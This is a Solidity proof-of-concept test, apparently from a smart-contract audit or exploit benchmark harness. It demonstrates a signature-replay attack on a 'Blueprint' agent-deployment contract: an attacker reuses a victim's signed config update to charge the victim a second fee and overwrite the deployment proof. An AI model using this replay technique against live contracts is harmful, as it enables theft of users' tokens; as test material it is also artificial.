// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_112_L11_r1 is ExhibitHarness {
    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _createAgent(address alice, bytes32 pid, string memory proposal, string memory serverURL)
        private
        returns (bytes32 requestID)
    {
        vm.prank(alice);
        requestID = blueprint.createAgentWithToken(pid, proposal, address(0), serverURL, address(mockToken));
    }

    function _signUpdate(bytes32 pid, string memory config) private view returns (bytes memory sig) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, config, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        sig = abi.encodePacked(r, s, v);
    }

    function _replayAndOverwrite(
        address bob,
        address worker,
        bytes32 pid,
        bytes32 requestID,
        string memory config1,
        bytes memory sig
    ) private {
        vm.prank(bob);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, requestID, config1, sig);

        string memory proof2 = "proof-v2";
        vm.prank(worker);
        blueprint.submitProofOfDeployment(pid, requestID, proof2);
        assertEq(blueprint.getDeploymentProof(requestID), proof2, "proof overwrite failed");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        address alice = vm.addr(0xA11CE);
        address bob = address(0xB0B);
        address worker = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);

        _setupPayment();

        mockToken.mint(alice, 1000e18);
        _victim(alice);
        _attacker(bob);
        _protocol(address(blueprint));

        vm.prank(alice);
        mockToken.approve(address(blueprint), type(uint256).max);

        bytes32 pid = keccak256("project-l11");
        bytes32 requestID = _createAgent(alice, pid, "base64Proposal", "app.crestal.network");

        vm.prank(worker);
        blueprint.submitDeploymentRequest(pid, requestID);

        string memory config1 = "config-v1";
        bytes memory sig = _signUpdate(pid, config1);

        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, requestID, config1, sig);

        string memory proof1 = "proof-v1";
        vm.prank(worker);
        blueprint.submitProofOfDeployment(pid, requestID, proof1);
        assertEq(blueprint.getDeploymentProof(requestID), proof1, "proof1 not set");

        _replayAndOverwrite(bob, worker, pid, requestID, config1, sig);

        assertEq(mockToken.balanceOf(alice), 800e18, "victim did not lose replay fee");
    }
}
